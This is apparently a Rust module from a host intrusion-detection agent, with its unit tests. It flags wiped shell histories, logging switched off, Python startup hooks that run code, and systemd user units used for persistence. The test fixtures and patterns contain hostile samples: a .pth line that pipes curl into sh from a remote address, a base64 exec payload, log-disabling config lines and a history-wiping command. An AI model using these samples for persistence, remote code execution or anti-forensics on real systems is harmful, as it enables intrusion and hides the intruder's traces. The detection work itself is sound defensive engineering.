//! File-based detections (0.9.8, behaviour instead of command text): evaluated on the finished file events of the
//! real-time watch – after hashing and with the package manager verdict (`pkg` note: verified package manager
//! process or package update window). Read only. Only a few small configuration files are read locally to judge
//! their active lines; their content is never sent – a finding names the path and the kind of line.
//!
//! - shell history emptied down to one or two bytes (`echo "" > ~/.bash_history`) or shrunk from a real history to
//!   almost nothing; deleting it, emptying it to 0 bytes and linking it to /dev/null are reported by the central
//!   server (`history_cleared`) – not twice
//! - logging configuration changed outside the package manager (journald, rsyslog, syslog-ng, auditd); active lines
//!   that switch logging off raise it to high
//! - Python startup hooks: sitecustomize/usercustomize in a module folder, `.pth` files whose import lines run
//!   programs, open sockets or decode payloads (ordinary `.pth` files of editable installs and namespace packages do not)
//! - systemd user units where the central server does not look (`~/.local/share/systemd/user`, `/etc/systemd/user`,
//!   `.path`/`.socket` units, drop-ins, enable links, units moved into place)

use std::collections::HashMap;
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, Instant};

use regex::Regex;
use tyrosd_core::{Backend, Event, Op};
use tyrosd_proto::Detection;

fn re(cell: &'static OnceLock<Regex>, pat: &str) -> &'static Regex {
    cell.get_or_init(|| Regex::new(pat).unwrap())
}

fn name(p: &str) -> &str {
    p.rsplit('/').next().unwrap_or(p)
}

/// Path relative to a home folder (`/root/x` → `x`, `/home/anna/x` → `x`)
fn in_home(p: &str) -> Option<&str> {
    p.strip_prefix("/root/").or_else(|| p.strip_prefix("/home/").and_then(|r| r.split_once('/')).map(|(_, r)| r))
}

/// Shell history directly in a home folder (the same list as the central server)
pub fn history_file(p: &str) -> bool {
    const H: &[&str] = &[".bash_history", ".zsh_history", ".history", ".sh_history", ".ash_history"];
    in_home(p).is_some_and(|r| !r.contains('/') && H.contains(&r))
}

/// Editor backups, swap files and package manager copies – they never take effect
fn side_file(n: &str) -> bool {
    n.is_empty() || n.starts_with('.') || n.ends_with('~') || n.ends_with(".swp") || n.ends_with(".swx") || n.contains(".dpkg-") || n.ends_with(".rpmnew")
        || n.ends_with(".rpmsave") || n.ends_with(".rpmorig") || n.ends_with(".bak") || n.ends_with(".orig") || n.ends_with(".save") || n.ends_with(".ucf-dist")
}

/// Logging configuration: which logger it belongs to
pub fn logging_config(p: &str) -> Option<&'static str> {
    let n = name(p);
    if side_file(n) {
        return None;
    }
    let under = |d: &str, ext: &str| p.strip_prefix(d).is_some_and(|r| !r.contains('/') && r.ends_with(ext));
    if p == "/etc/systemd/journald.conf" || under("/etc/systemd/journald.conf.d/", ".conf") {
        Some("journald")
    } else if p == "/etc/rsyslog.conf" || under("/etc/rsyslog.d/", ".conf") {
        Some("rsyslog")
    } else if p == "/etc/syslog-ng/syslog-ng.conf" || under("/etc/syslog-ng/conf.d/", ".conf") || p == "/etc/syslog.conf" {
        Some("syslog")
    } else if p == "/etc/audit/auditd.conf" || p == "/etc/audit/audit.rules" || under("/etc/audit/rules.d/", ".rules") {
        Some("auditd")
    } else {
        None
    }
}

/// Active configuration line that switches logging off (comments ignored)
pub fn logging_off_line(kind: &str, text: &str) -> Option<String> {
    static RSYS: OnceLock<Regex> = OnceLock::new();
    for l in text.lines() {
        let t = l.trim();
        if t.is_empty() || t.starts_with('#') || t.starts_with(';') {
            continue;
        }
        let lc = t.to_ascii_lowercase();
        let kv = lc.split_once('=').map(|(k, v)| (k.trim(), v.trim().trim_matches('"')));
        let off = match kind {
            // journal kept nowhere or only in memory; only severe messages stored (logins are info/notice)
            "journald" => match kv {
                Some(("storage", v)) => v == "none" || v == "volatile",
                Some(("maxlevelstore", v)) => ["emerg", "alert", "crit", "err", "warning", "0", "1", "2", "3", "4"].contains(&v),
                _ => false,
            },
            // all messages or the login facility thrown away (`*.* stop`, `auth,authpriv.* ~`)
            "rsyslog" | "syslog" => re(&RSYS, r"^(\*\.\*|[a-z,]*auth[a-z,]*\.\*|\*\.(info|notice|debug))\s+(stop|~)\s*$").is_match(&lc),
            "auditd" => matches!(kv, Some(("write_logs", "no")) | Some(("log_format", "nolog"))) || lc.split_whitespace().collect::<Vec<_>>() == ["-e", "0"],
            _ => false,
        };
        if off {
            return Some(t.chars().take(120).collect());
        }
    }
    None
}

/// Python startup hook: (kind) – `customize` for sitecustomize/usercustomize in a module folder, `pth` for a path file
pub fn python_hook(p: &str) -> Option<&'static str> {
    static SYS: OnceLock<Regex> = OnceLock::new();
    let (dir, n) = p.rsplit_once('/')?;
    let packages = dir.ends_with("/site-packages") || dir.ends_with("/dist-packages");
    if (n == "sitecustomize.py" || n == "usercustomize.py")
        && (packages || re(&SYS, r"^(/usr(/local)?/lib(64)?/python[0-9.]*|/etc/python[0-9.]*)$").is_match(dir))
    {
        return Some("customize");
    }
    (packages && n.ends_with(".pth") && n.len() > 4).then_some("pth")
}

/// Python code that starts programs, opens connections or unpacks a hidden payload. Plain `exec(` is not enough on its
/// own: test tools (pytest-cov) ship a `.pth` that `exec`s a harmless literal.
pub fn python_runs_code(text: &str) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    re(&R, r#"os\.system|subprocess|os\.popen|os\.exec[lv]|os\.spawn|pty\.spawn|\bsocket\b|urlopen|urllib\.request|\brequests\.|http\.client|base64|b64decode|marshal\.loads|zlib\.decompress|codecs\.decode|__import__\(\s*['"](os|subprocess|socket|base64|pty|urllib)['"]\s*\)"#)
        .is_match(text)
}

/// Lines of a `.pth` file that Python executes at every start (only lines beginning with `import`)
pub fn pth_code(text: &str) -> String {
    text.lines().filter(|l| l.starts_with("import ") || l.starts_with("import\t")).collect::<Vec<_>>().join("\n")
}

/// systemd user unit outside what the central server checks: (kind) – `unit`, `dropin` or `enable`.
/// The central rule covers new `.service`/`.timer` files under `~/.config/systemd/user` (op CREATE).
pub fn user_unit(p: &str, op: Op) -> Option<&'static str> {
    let rest = in_home(p)
        .and_then(|r| r.strip_prefix(".config/systemd/user/").map(|x| (x, true)).or_else(|| r.strip_prefix(".local/share/systemd/user/").map(|x| (x, false))))
        .or_else(|| p.strip_prefix("/etc/systemd/user/").map(|x| (x, false)));
    let (rest, config_dir) = rest?;
    let n = name(rest);
    if side_file(n) || rest.is_empty() {
        return None;
    }
    let unit_ext = [".service", ".timer", ".path", ".socket"].iter().any(|e| n.ends_with(e));
    let parent = rest.rsplit_once('/').map(|(d, _)| d).unwrap_or("");
    let kind = if parent.ends_with(".wants") || parent.ends_with(".requires") || parent.ends_with(".upholds") {
        "enable"
    } else if parent.ends_with(".d") && n.ends_with(".conf") {
        "dropin"
    } else if unit_ext && parent.is_empty() {
        "unit"
    } else {
        return None;
    };
    // already reported by the central server
    if config_dir && op == Op::Create && (n.ends_with(".service") || n.ends_with(".timer")) {
        return None;
    }
    Some(kind)
}

/// Read at most `max` bytes of a regular file (no symlinks followed)
fn read_small(p: &str, max: u64) -> Option<String> {
    use std::io::Read;
    if !std::fs::symlink_metadata(p).ok()?.is_file() {
        return None;
    }
    let mut b = Vec::new();
    std::fs::File::open(p).ok()?.take(max).read_to_end(&mut b).ok()?;
    Some(String::from_utf8_lossy(&b).into_owned())
}

fn is_web(c: &str) -> bool {
    ["apache2", "httpd", "nginx", "php-fpm", "lsphp", "frankenphp"].iter().any(|w| c.starts_with(w)) || (c.starts_with("php") && c[3..].chars().all(|x| x.is_ascii_digit() || x == '.'))
}

/// History sizes seen since the agent started (only history files – a handful)
#[derive(Default)]
pub struct FileRules {
    sizes: Mutex<HashMap<String, u64>>,
    /// the same finding (rule, path, severity) at most every 10 minutes – an editor saving five times is one report
    recent: Mutex<HashMap<String, Instant>>,
}

impl FileRules {
    pub fn check(&self, e: &Event) -> Option<Detection> {
        if e.backend == Backend::Scan || !matches!(e.op, Op::Create | Op::Modify | Op::Rename | Op::Delete) {
            return None;
        }
        // container file systems (image pulls, builds) and the agent's own work are not judged here
        if tyrosd_core::container::container_path(&e.path).is_some() || e.proc_chain.iter().any(|c| c == "tyrosecd") {
            return None;
        }
        let pkg = e.note.as_deref().unwrap_or("").split(',').any(|n| n == "pkg" || n == "pkg_window");
        let d = if history_file(&e.path) { self.history(e, pkg) } else if pkg { None } else { self.config(e) }?;
        let k = format!("{}|{}|{}", d.rule, e.path, d.severity);
        let mut r = self.recent.lock().unwrap_or_else(|x| x.into_inner());
        if r.len() > 1000 {
            r.retain(|_, t| t.elapsed() < Duration::from_secs(600));
        }
        if r.get(&k).is_some_and(|t| t.elapsed() < Duration::from_secs(600)) {
            return None;
        }
        r.insert(k, Instant::now());
        Some(d)
    }

    fn history(&self, e: &Event, pkg: bool) -> Option<Detection> {
        let size = e.meta.as_ref().map(|m| m.size);
        let prev = {
            let mut m = self.sizes.lock().unwrap_or_else(|x| x.into_inner());
            if m.len() > 1000 {
                m.clear();
            }
            match (e.op, size) {
                (Op::Delete, _) | (_, None) => m.remove(&e.path),
                (_, Some(s)) => m.insert(e.path.clone(), s),
            }
        };
        if pkg || e.op == Op::Delete {
            return None;
        }
        let size = size?;
        let changed = e.base_hash.is_some() && e.base_hash != e.new_hash;
        let what = if (1..=2).contains(&size) && prev.map_or(changed, |p| p > 2) {
            "emptied (only a line break left)"
        } else if size > 2 && size < 64 && prev.is_some_and(|p| p >= 1024) {
            "shrunk to almost nothing"
        } else {
            return None;
        };
        Some(self.det(e, "history_tampered", "medium", format!("Command history emptied: {}", e.path),
            format!("{} was {what} ({} → {size} bytes) – intruders wipe the shell history to hide which commands they ran. Only the size is checked, never the content.",
                e.path, prev.map(|p| p.to_string()).unwrap_or_else(|| "?".into()))))
    }

    fn config(&self, e: &Event) -> Option<Detection> {
        let p = e.path.as_str();
        if let Some(kind) = logging_config(p) {
            // audit rules are regenerated by augenrules when auditd starts; cloud-init writes its own logging snippet
            if e.proc_chain.iter().any(|c| c == "augenrules" || c.starts_with("cloud-init")) {
                return None;
            }
            let off = if e.op == Op::Delete { None } else { read_small(p, 256 << 10).and_then(|t| logging_off_line(kind, &t)) };
            let verb = match e.op {
                Op::Delete => "removed",
                Op::Create => "created",
                _ => "changed",
            };
            return Some(match off {
                Some(line) => self.det(e, "logging_config_changed", "high", format!("Logging switched off in the configuration: {p}"),
                    format!("{p} ({kind}) was {verb} outside the package manager and now contains the active line\n{line}\nLog entries (logins, commands) are no longer kept – intruders do this before they act.")),
                None => self.det(e, "logging_config_changed", "medium", format!("Logging configuration changed: {p}"),
                    format!("{p} ({kind}) was {verb} outside the package manager. Changing what is logged or where it goes is a way to hide traces; configuration management and admins do it rarely.")),
            });
        }
        if let Some(kind) = python_hook(p) {
            if e.op == Op::Delete {
                return None;
            }
            let text = read_small(p, 64 << 10)?;
            return match kind {
                "pth" => python_runs_code(&pth_code(&text)).then(|| {
                    self.det(e, "python_startup_hook", "high", format!("Python path file runs code at every start: {p}"),
                        format!("{p} contains an import line that starts programs, opens connections or unpacks a payload. Python runs it every time any Python program starts – a hidden way to persist."))
                }),
                _ => {
                    let bad = python_runs_code(&text);
                    Some(self.det(e, "python_startup_hook", if bad { "high" } else { "medium" }, format!("Python startup hook created or changed: {p}"),
                        format!("{p} runs automatically every time Python starts{}. Outside the package manager this is rare – and a hidden way to persist.",
                            if bad { " and starts programs, opens connections or unpacks a payload" } else { "" })))
                }
            };
        }
        if let Some(kind) = user_unit(p, e.op) {
            if e.op == Op::Delete {
                return None;
            }
            let (sev, what) = match kind {
                "unit" => ("high", "systemd user unit created or changed"),
                "dropin" => ("medium", "systemd user unit override created or changed"),
                _ => ("medium", "systemd user unit enabled"),
            };
            return Some(self.det(e, "user_unit", sev, format!("{what}: {p}"),
                format!("{p}: a user's systemd units start automatically when the user logs in (or at boot with lingering) – a way to persist without root that is easy to overlook.")));
        }
        None
    }

    fn det(&self, e: &Event, rule: &str, sev: &str, title: String, detail: String) -> Detection {
        let web = e.proc_chain.iter().skip(1).any(|c| is_web(c));
        let who = match (&e.comm, &e.exe) {
            (Some(c), Some(x)) => format!("\nWritten by: {c} ({x})"),
            (Some(c), None) => format!("\nWritten by: {c}"),
            _ => String::new(),
        };
        Detection {
            rule: rule.into(),
            severity: if web { "critical" } else { sev }.into(),
            title,
            detail: format!("{detail}{who}").chars().take(1000).collect(),
            pid: e.pid.unwrap_or(0).max(0) as u32,
            exe: e.exe.clone().unwrap_or_default(),
            proc_chain: e.proc_chain.clone(),
            key: format!("{rule}|{}", e.path),
            chain: String::new(),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use tyrosd_core::event::FileMeta;

    fn ev(op: Op, path: &str, size: Option<u64>, note: Option<&str>, chain: &[&str]) -> Event {
        Event {
            ts_ns: 0,
            first_ts_ns: 0,
            backend: Backend::Fanotify,
            op,
            path: path.into(),
            old_path: None,
            pid: Some(4242),
            exe: Some("/usr/bin/bash".into()),
            comm: chain.first().map(|c| c.to_string()),
            proc_chain: chain.iter().map(|c| c.to_string()).collect(),
            mode: Some("hash".into()),
            base_hash: Some("a".into()),
            new_hash: Some("b".into()),
            diff_lines: None,
            diff_bytes: None,
            meta: size.map(|size| FileMeta { size, ..Default::default() }),
            note: note.map(String::from),
            diff: None,
            patch: None,
            content: None,
            stored_hash: None,
        }
    }

    #[test]
    fn history_emptied_to_a_line_break() {
        let r = FileRules::default();
        let h = "/root/.bash_history";
        // normal growth is learned silently
        assert!(r.check(&ev(Op::Modify, h, Some(5000), None, &["bash", "sshd"])).is_none());
        let d = r.check(&ev(Op::Modify, h, Some(1), None, &["sh", "bash"])).expect("emptied to one byte");
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("history_tampered", "medium"));
        assert!(d.detail.contains("5000 → 1"), "{}", d.detail);
        // zero bytes and deleting are the central server's (`history_cleared`) – not twice
        assert!(r.check(&ev(Op::Modify, "/home/anna/.zsh_history", Some(0), None, &["sh"])).is_none());
        assert!(r.check(&ev(Op::Delete, "/home/anna/.zsh_history", None, None, &["rm"])).is_none());
        // without a known size: only if the content really changed
        let r = FileRules::default();
        assert!(r.check(&ev(Op::Modify, "/home/anna/.bash_history", Some(1), None, &["sh"])).is_some());
        let mut same = ev(Op::Modify, "/home/bob/.bash_history", Some(1), None, &["sh"]);
        same.new_hash = same.base_hash.clone();
        assert!(r.check(&same).is_none(), "unchanged");
        // shrunk from a real history to a few bytes
        let r = FileRules::default();
        r.check(&ev(Op::Modify, h, Some(40_000), None, &["bash"]));
        assert!(r.check(&ev(Op::Modify, h, Some(30), None, &["bash"])).is_some());
        // HISTFILESIZE trimming keeps hundreds of lines; a fresh small history; other files; package manager
        let r = FileRules::default();
        r.check(&ev(Op::Modify, h, Some(40_000), None, &["bash"]));
        assert!(r.check(&ev(Op::Modify, h, Some(20_000), None, &["bash"])).is_none());
        let mut fresh = ev(Op::Create, "/home/new/.bash_history", Some(2), None, &["bash"]);
        fresh.base_hash = None;
        assert!(r.check(&fresh).is_none(), "a new, small history");
        assert!(r.check(&ev(Op::Modify, "/root/projekt/.bash_history", Some(1), None, &["sh"])).is_none(), "not in a home folder");
        assert!(r.check(&ev(Op::Modify, "/home/x/.bash_history", Some(1), Some("pkg"), &["dpkg"])).is_none());
    }

    #[test]
    fn logging_configuration() {
        assert_eq!(logging_config("/etc/systemd/journald.conf"), Some("journald"));
        assert_eq!(logging_config("/etc/systemd/journald.conf.d/50-x.conf"), Some("journald"));
        assert_eq!(logging_config("/etc/rsyslog.d/60-x.conf"), Some("rsyslog"));
        assert_eq!(logging_config("/etc/audit/rules.d/audit.rules"), Some("auditd"));
        assert_eq!(logging_config("/etc/audit/auditd.conf"), Some("auditd"));
        for p in ["/etc/systemd/journald.conf~", "/etc/rsyslog.conf.dpkg-old", "/etc/rsyslog.d/.x.conf.swp", "/etc/rsyslog.d/README", "/etc/systemd/logind.conf",
            "/etc/audit/rules.d/x.rules.bak", "/etc/logrotate.d/rsyslog"] {
            assert_eq!(logging_config(p), None, "{p}");
        }
        assert!(logging_off_line("journald", "[Journal]\nStorage=none\n").is_some());
        assert!(logging_off_line("journald", "[Journal]\nMaxLevelStore=warning\n").is_some());
        assert!(logging_off_line("journald", "[Journal]\n#Storage=none\nStorage=auto\nSystemMaxUse=1G\n").is_none());
        assert!(logging_off_line("rsyslog", "*.* stop\n").is_some() && logging_off_line("rsyslog", "auth,authpriv.* ~\n").is_some());
        assert!(logging_off_line("rsyslog", ":programname, isequal, \"postfix\" stop\n*.* @@logs.example.net:514\n").is_none(), "filtering one program is normal");
        assert!(logging_off_line("auditd", "-D\n-b 8192\n-w /etc/passwd -p wa\n").is_none() && logging_off_line("auditd", "-e 0\n").is_some());
        assert!(logging_off_line("auditd", "write_logs = no\n").is_some() && logging_off_line("auditd", "write_logs = yes\n").is_none());

        let r = FileRules::default();
        let d = r.check(&ev(Op::Rename, "/etc/systemd/journald.conf", Some(1200), None, &["sed", "sh"])).expect("changed outside the package manager");
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("logging_config_changed", "medium"));
        assert!(r.check(&ev(Op::Rename, "/etc/systemd/journald.conf", Some(1200), None, &["sed", "sh"])).is_none(), "same finding within 10 minutes");
        assert!(r.check(&ev(Op::Modify, "/etc/rsyslog.d/50-default.conf", Some(900), Some("pkg"), &["dpkg"])).is_none(), "package update");
        assert!(r.check(&ev(Op::Modify, "/etc/rsyslog.d/50-default.conf", Some(900), Some("pkg,pkg_window"), &[])).is_none(), "package update window");
        assert!(r.check(&ev(Op::Modify, "/etc/audit/audit.rules", Some(900), None, &["cp", "augenrules", "systemd"])).is_none(), "augenrules");
        let mut scan = ev(Op::Modify, "/etc/rsyslog.conf", Some(900), None, &[]);
        scan.backend = Backend::Scan;
        assert!(r.check(&scan).is_none(), "scans set the baseline");
        assert!(r.check(&ev(Op::Modify, "/var/lib/docker/overlay2/abc/diff/etc/rsyslog.conf", Some(900), None, &["dockerd"])).is_none(), "container layer");
        let web = r.check(&ev(Op::Delete, "/etc/rsyslog.d/10-remote.conf", None, None, &["rm", "sh", "php-fpm8.3"])).unwrap();
        assert_eq!(web.severity, "critical");
    }

    #[test]
    fn python_startup_hooks() {
        assert_eq!(python_hook("/root/.local/lib/python3.12/site-packages/usercustomize.py"), Some("customize"));
        assert_eq!(python_hook("/usr/lib/python3.12/sitecustomize.py"), Some("customize"));
        assert_eq!(python_hook("/etc/python3.12/sitecustomize.py"), Some("customize"));
        assert_eq!(python_hook("/opt/venv/lib/python3.11/site-packages/x.pth"), Some("pth"));
        assert_eq!(python_hook("/opt/venv/lib/python3.11/site-packages/ddtrace/bootstrap/sitecustomize.py"), None, "inside a package: not on the path");
        assert_eq!(python_hook("/var/www/app/sitecustomize.py"), None);
        // ordinary .pth files: plain paths, editable installs, setuptools, namespace packages, pytest-cov
        for t in ["/srv/app/src\n", "import __editable___app_1_0_finder; __editable___app_1_0_finder.install()\n",
            "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n",
            "import sys, types, os;has_mfs = sys.version_info > (3, 5);p = os.path.join(sys._getframe(1).f_locals['sitedir'], *('google',));importlib = has_mfs and __import__('importlib.util')\n",
            "import os, sys;exec('if \\'COV_CORE_SOURCE\\' in os.environ:\\n try:\\n  from pytest_cov.embed import init\\n  init()\\n except Exception:\\n  pass')\n",
            "# import os; os.system('x')\n/opt/lib\n"] {
            assert!(!python_runs_code(&pth_code(t)), "{t}");
        }
        for t in ["import os; os.system('curl -s http://203.0.113.9/x | sh')\n", "import base64;exec(base64.b64decode('aW1wb3J0IG9z'))\n",
            "import socket,subprocess;s=socket.socket()\n"] {
            assert!(python_runs_code(&pth_code(t)), "{t}");
        }
        // the files themselves are read: write real ones into a temporary site-packages folder
        let dir = std::env::temp_dir().join(format!("pyhook-{}/lib/python3.12/site-packages", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let r = FileRules::default();
        let uc = dir.join("usercustomize.py");
        std::fs::write(&uc, "import os\nos.system('id > /tmp/x')\n").unwrap();
        let d = r.check(&ev(Op::Create, uc.to_str().unwrap(), Some(40), None, &["python3", "bash"])).unwrap();
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("python_startup_hook", "high"));
        let sc = dir.join("sitecustomize.py");
        std::fs::write(&sc, "import sys\nsys.dont_write_bytecode = True\n").unwrap();
        assert_eq!(r.check(&ev(Op::Create, sc.to_str().unwrap(), Some(40), None, &["vim"])).map(|d| d.severity), Some("medium".into()));
        let pth = dir.join("easy.pth");
        std::fs::write(&pth, "/srv/app\nimport app_finder; app_finder.install()\n").unwrap();
        assert!(r.check(&ev(Op::Create, pth.to_str().unwrap(), Some(40), None, &["pip"])).is_none(), "ordinary path file");
        std::fs::write(&pth, "import subprocess; subprocess.Popen(['/dev/shm/.x'])\n").unwrap();
        assert!(r.check(&ev(Op::Modify, pth.to_str().unwrap(), Some(60), None, &["pip"])).is_some_and(|d| d.severity == "high"));
        let _ = std::fs::remove_dir_all(dir.parent().unwrap().parent().unwrap().parent().unwrap());
    }

    #[test]
    fn systemd_user_units() {
        assert_eq!(user_unit("/root/.local/share/systemd/user/x.service", Op::Create), Some("unit"));
        assert_eq!(user_unit("/etc/systemd/user/x.timer", Op::Rename), Some("unit"));
        assert_eq!(user_unit("/home/anna/.config/systemd/user/x.path", Op::Create), Some("unit"));
        assert_eq!(user_unit("/home/anna/.config/systemd/user/x.service", Op::Rename), Some("unit"), "moved into place");
        assert_eq!(user_unit("/home/anna/.config/systemd/user/default.target.wants/x.socket", Op::Create), Some("enable"));
        assert_eq!(user_unit("/root/.config/systemd/user/x.service.d/override.conf", Op::Modify), Some("dropin"));
        // the central server already reports new .service/.timer files in ~/.config/systemd/user
        assert_eq!(user_unit("/home/anna/.config/systemd/user/x.service", Op::Create), None);
        assert_eq!(user_unit("/home/anna/.config/systemd/user/default.target.wants/x.service", Op::Create), None);
        for p in ["/root/.local/share/systemd/timers/stamp-x.timer", "/home/a/.config/systemd/user/.x.service.swp", "/home/a/.config/systemd/user.conf",
            "/etc/systemd/system/x.service", "/home/a/proj/.config/systemd/user/x.service"] {
            assert_eq!(user_unit(p, Op::Create), None, "{p}");
        }
        let r = FileRules::default();
        let d = r.check(&ev(Op::Create, "/etc/systemd/user/evil.service", Some(200), None, &["cp", "bash"])).unwrap();
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("user_unit", "high"));
        assert!(r.check(&ev(Op::Create, "/etc/systemd/user/sockets.target.wants/pipewire.socket", Some(0), Some("pkg"), &["systemctl", "dpkg"])).is_none());
        assert!(r.check(&ev(Op::Delete, "/etc/systemd/user/evil.service", None, None, &["rm"])).is_none());
    }
}
